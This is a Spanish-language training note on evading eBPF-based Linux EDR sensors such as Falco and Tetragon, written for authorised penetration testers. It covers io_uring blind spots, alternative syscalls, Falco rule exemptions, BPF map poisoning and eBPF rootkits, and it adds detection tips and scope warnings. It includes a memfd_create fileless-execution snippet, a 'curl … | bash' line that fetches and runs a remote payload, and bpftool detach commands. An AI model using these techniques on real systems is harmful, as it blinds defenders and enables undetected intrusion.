---
tags:
  - Evasion
  - Linux
  - EDR
Descripción: "Las cuatro clases de evasión contra un sensor eBPF: salir del camino del syscall, atacar la regla, envenenar los maps del agente y esconderse antes del ring buffer"
Fecha de actualización: 2026-12-26
Nota previa: "[[33 - Telemetría de Linux - auditd, eBPF y los sensores modernos]]"
Nota siguiente: "[[35 - Ataque detection-aware de principio a fin]]"
Area: "[[EDR en Linux.base|EDR en Linux]]"
---

La taxonomía de [[03 - Tipos de bypass y la cadena de evasión|la nota 03]] se traslada a Linux sin cambios, y resulta especialmente clara porque la arquitectura de eBPF de [[33 - Telemetría de Linux - auditd, eBPF y los sensores modernos|la nota anterior]] expone cuatro puntos de ataque bien separados: <mark style="background: #ADCCFFA6;">el **camino del syscall**, la **regla**, los ***maps*** del agente y el **transporte** hasta userland</mark>.

Lo interesante es que, a diferencia de Windows, aquí el bypass más potente no es técnico sino **arquitectónico**: existe una interfaz entera del kernel por la que se puede trabajar sin generar los syscalls que todo el mundo vigila.

# 1 · Perceptual — salir del camino del syscall

## io_uring: el punto ciego estructural

<mark style="background: #ADCCFFA6;">`io_uring` es una interfaz de E/S asíncrona en la que el proceso deposita operaciones en una cola compartida con el kernel y el kernel las ejecuta **sin pasar por los syscalls clásicos**</mark>: leer, escribir, abrir ficheros, conectar sockets y aceptar conexiones se hacen a través de la cola, no por `openat`/`read`/`connect`.

La consecuencia para la detección es brutal. ARMO publicó el análisis de referencia: <mark style="background: #FF5582A6;">una herramienta cuya lógica se apoya en interceptar syscalls **no ve nada**</mark>, y en sus pruebas tanto Falco como Microsoft Defender perdieron la actividad por completo; sobre Tetragon señalan que cubrirla requiere conocimiento experto del producto. Es el bypass **perceptual** canónico de Linux: el dato no se genera en el sitio donde el sensor mira.

> [!warning]+ No es gratis, y está cerrándose
> Dos matices: *(1)* el propio `io_uring_setup` es un syscall, y detectarlo es trivial si alguien lo ha pensado — lo que ha llevado a varias distribuciones y a Google a restringir o deshabilitar `io_uring` por defecto en entornos sensibles; *(2)* un agente moderno puede engancharse a los *hooks* LSM o a funciones internas del kernel en lugar de a los syscalls, y ahí la actividad de `io_uring` sí aparece. <mark style="background: #FFB8EBA6;">La ventana es real y temporal: verifícala en el objetivo, no la asumas</mark>.

## Primos pequeños del mismo truco

El patrón «usar la variante que la regla no nombra» funciona sorprendentemente bien:

| En vez de | Usa | Por qué funciona |
| --- | --- | --- |
| `execve` | `execveat` (incluido `execveat(fd, "", …, AT_EMPTY_PATH)`) | Muchas reglas de `auditd` nombran solo `execve` |
| `open` | `openat`, `openat2` | Mismo motivo |
| Binario en disco | `memfd_create` + `execveat` | No hay fichero que vigilar… pero `memfd` sí se vigila |
| `ptrace` | `process_vm_writev` | Inyección sin el syscall marcado |

El caso de `memfd` merece verse porque es **la** ejecución sin fichero de Linux y se explica en tres llamadas:

```c
// 1 · Un fichero que solo existe en memoria (tmpfs anónimo), sin ruta en el FS
int fd = memfd_create("nada", MFD_CLOEXEC);
// 2 · Se escribe el ELF en él
write(fd, elf_bytes, elf_len);
// 3 · Se ejecuta por descriptor, sin nombre de ruta
char *argv[] = {"nada", NULL};
execveat(fd, "", argv, environ, AT_EMPTY_PATH);
```

Equivalente desde shell, sin compilar nada:

```shell-session
$ exec 3<>/dev/shm/x ; rm /dev/shm/x      # variante clásica con fichero borrado
$ curl -s http://host/payload | bash      # ni siquiera toca disco
```

> [!warning]+ Por qué `memfd` es un mal escondite en 2026
> <mark style="background: #FF5582A6;">No hay fichero, pero **sí hay rastro, y muy limpio**</mark>: el proceso resultante tiene `/proc/<pid>/exe` apuntando a `memfd:nada (deleted)`, y eso es trivial de buscar y no tiene uso legítimo frecuente. Falco trae reglas de serie para ejecución desde `memfd`, y `auditd` registra el `memfd_create`. Es el patrón inverso al de Windows: allí la memoria no respaldada es el problema; aquí **lo es el nombre del descriptor**.
>
> Comprobación de una línea, útil tanto para cazar como para medirte a ti mismo:
> ```shell-session
> $ ls -l /proc/*/exe 2>/dev/null | grep -i 'memfd\|(deleted)'
> ```

Es un bypass **lógico**, no perceptual: el kernel genera el evento, la regla no lo casa. Dura hasta que alguien actualiza la regla.

# 2 · Lógico — atacar la regla

Las reglas de Falco y Tetragon son YAML con condiciones sobre campos del evento. Conviene leer una entera, porque <mark style="background: #ADCCFFA6;">el bypass casi siempre está escrito literalmente en la propia regla</mark>. Ejemplo **didáctico**, con la estructura real de Falco:

```yaml
- list: trusted_readers
  items: [sshd, systemd, cron, backup-agent]

- macro: sensitive_files
  condition: fd.name startswith /etc/shadow or fd.name startswith /etc/sudoers

- rule: Lectura de fichero sensible por proceso no confiable
  desc: Alguien distinto de los binarios de gestión lee /etc/shadow
  condition: >
    open_read and sensitive_files
    and not proc.name in (trusted_readers)
    and not container.image.repository = "registro.interno/backup"
  output: >
    Fichero sensible leído (file=%fd.name proc=%proc.name
    pproc=%proc.pname user=%user.name container=%container.id)
  priority: WARNING
  tags: [filesystem, mitre_credential_access, T1003]
```

| Pieza | Qué hace | Dónde está tu hueco |
| --- | --- | --- |
| `list:` | Conjunto reutilizable de valores | <mark style="background: #FF5582A6;">Llámate como uno de ellos</mark>: la condición compara `proc.name`, no la identidad real del binario |
| `macro:` | Condición reutilizable | Si la macro casa por prefijo de ruta, un *symlink* o un *bind mount* puede evitarla |
| `condition:` | La lógica, en sintaxis de filtro de sysdig | Cada cláusula `and not …` es una exención |
| `output:` | Campos que verá el analista | Te dice **qué** correlaciona el SOC y qué no mira |
| `priority:` | Severidad | `NOTICE`/`INFORMATIONAL` suele no llegar a alertar |
| `tags:` | Mapeo a ATT&CK | Permite ver qué técnicas cubre el despliegue… y cuáles no |

Las dos líneas `and not` del ejemplo son el bypass completo: ejecutar desde un proceso llamado `cron`, o desde un contenedor de esa imagen, y la regla no dispara aunque el evento se capture íntegro en el kernel. <mark style="background: #8000E1A6;">No has evadido el sensor: has leído su configuración</mark>. Por eso `/etc/falco/rules.d/` y el ConfigMap de Falco en Kubernetes son objetivos de reconocimiento de primer orden, y por eso que sean legibles por cualquier usuario es un hallazgo de informe.

Las debilidades recurrentes, con esto en la cabeza:

- **Listas de exención.** Las reglas de ejemplo excluyen procesos y rutas «de confianza» para bajar falsos positivos. Un binario que se llame como uno de ellos, o que viva en un directorio exento, pasa.
- **Contenedores y *namespaces*.** Condiciones escritas sobre `container.id`, rutas del host o PIDs del host pueden no evaluar lo que crees dentro de un *PID namespace* o un *mount namespace* propio.
- **Reglas de ejemplo sin adaptar.** El conjunto por defecto cubre lo evidente. Si el cliente no lo ha tuneado, el hueco es grande — y es un hallazgo de informe más valioso que explotarlo.

Herramientas de investigación como **`Furtex`** catalogan precisamente categorías de bypass contra reglas de Falco; úsalas como mapa de lo que hay que comprobar, no como un ejecutable que subir al objetivo.

# 3 · Configuración — envenenar los *maps*

Aquí está la familia más interesante y la que mejor ilustra que <mark style="background: #8000E1A6;">la memoria compartida entre el programa eBPF y su agente es una superficie de ataque</mark>.

Los *maps* contienen la configuración viva del sensor: filtros, listas de PIDs a ignorar, flags de activación. El trabajo de 0xMatheuZ demostró que, con privilegios suficientes, **escribir en los maps de Falco desde userland suprime su monitorización de syscalls** sin tocar el agente ni descargar nada: el programa sigue cargado, sigue ejecutándose y deja de reportar lo que le digas.

La mitigación existe y conviene conocerla porque te dice cuándo **no** va a funcionar: un programa **BPF-LSM** enganchado al hook `security_bpf_map` puede restringir la escritura a esos maps al propio proceso del agente. Si el cliente lo ha hecho, esta vía está cerrada.

```shell-session
# Reconocimiento previo: ¿qué maps hay y quién los posee?
$ sudo bpftool map list
$ sudo bpftool map dump id <ID>
$ sudo bpftool prog show id <ID> --pretty    # programas de tipo lsm = enforcement presente
```

Variantes del mismo eje: **descargar o desenganchar el programa** (`bpftool prog detach`), matar el agente de userland (el programa sigue cargado pero nadie lee el *ring buffer*), o reescribir la configuración en disco y reiniciar el servicio. Todas requieren root y todas son ruidosas: el syscall `bpf()` está instrumentado por los propios sensores.

# 4 · Transporte — esconderse antes de que el evento llegue

La última clase es la que usan los rootkits de eBPF, y es la más difícil de detectar: <mark style="background: #FFB86CA6;">en vez de impedir que el evento se genere, se **filtra en el camino** entre el kernel y el agente de userland</mark>.

Un programa eBPF propio, enganchado a los mismos puntos y con prioridad adecuada, puede alterar los datos que se devuelven a userland: ocultar un PID de la enumeración de `/proc`, suprimir una conexión de la salida de red, o falsear el contenido leído de un fichero. La investigación pública reporta que ocultación de procesos y de red de este tipo ha derrotado a **Falco, Tracee** y a herramientas específicas de detección de rootkits, porque los eventos de los procesos ocultos se filtran antes de llegar al agente.

> [!danger]+ Esto es un rootkit, con todo lo que implica
> Cargar un programa eBPF que manipula lo que el sistema reporta es, a efectos prácticos y legales, instalar un rootkit en una máquina del cliente. <mark style="background: #FF5582A6;">No entra en el alcance de un pentest ordinario</mark>: requiere autorización explícita como parte de un ejercicio de emulación de adversario, con inventario de lo instalado y procedimiento de retirada verificado. Y deja al host en un estado que el cliente no puede auditar — que es justo lo contrario de lo que le estás vendiendo. Ver [[01 - Reglas, legalidad y conducta]].

# La tabla de decisión

| Clase | Técnica | Requisitos | Durabilidad |
| --- | --- | --- | --- |
| Perceptual | `io_uring` | Ninguno especial | Alta mientras no se cubra; se está cerrando |
| Lógico | Syscall alternativo (`execveat`, `openat2`) | Ninguno | Baja: una línea de regla lo cierra |
| Lógico | Exenciones y *namespaces* | Conocer la regla | Media |
| Configuración | Envenenar *maps* | **root** / `CAP_BPF` | Alta si no hay BPF-LSM |
| Configuración | Descargar programa / matar agente | **root** | Baja: el silencio es la alerta |
| Transporte | Rootkit eBPF | **root** + desarrollo | Alta y **fuera de alcance** sin autorización |

> [!important]+ Lo que de verdad funciona en un engagement de Linux
> Igual que en Windows, lo barato y duradero es **coexistir**: operar con binarios que ya están en el host, evitar `memfd` y `ptrace`, no cargar módulos, mover el trabajo pesado fuera del objetivo, y salir por canales con tráfico legítimo. <mark style="background: #ADCCFFA6;">La ventaja real en Linux no es que haya mejores evasiones: es que la **instrumentación suele estar peor configurada**</mark> —reglas de ejemplo sin tunear, enforcement de Tetragon inactivo por configuración de kernel, `auditd` perdiendo eventos—, y eso se descubre con el inventario de la nota anterior, no con una técnica.

Fuentes: [ARMO — *io_uring rootkit bypasses Linux security tools*](https://www.armosec.io/blog/io_uring-rootkit-bypasses-linux-security/) · [0xMatheuZ — *BPF Map Poisoning: Attacking Falco from the Inside*](https://matheuzsecurity.github.io/hacking/bpf-map-poisoning-edr-evasion/) y [*Breaking eBPF Security: How Kernel Rootkits Blind Observability Tools*](https://matheuzsecurity.github.io/hacking/ebpf-security-tools-hacking/) · [MatheuZSecurity/Furtex](https://github.com/MatheuZSecurity/Furtex) · [Kernel docs — *BPF LSM y `security_bpf_map`*](https://docs.kernel.org/bpf/prog_lsm.html) · [Cilium — *Tetragon enforcement*](https://tetragon.io/docs/concepts/enforcement/) · [Falco — *Rules*](https://falco.org/docs/rules/) · [`io_uring` manual](https://man7.org/linux/man-pages/man7/io_uring.7.html) · [systemshardening.com — *eBPF verifier bugs*](https://www.systemshardening.com/articles/observability/ebpf-verifier-privilege-escalation/).
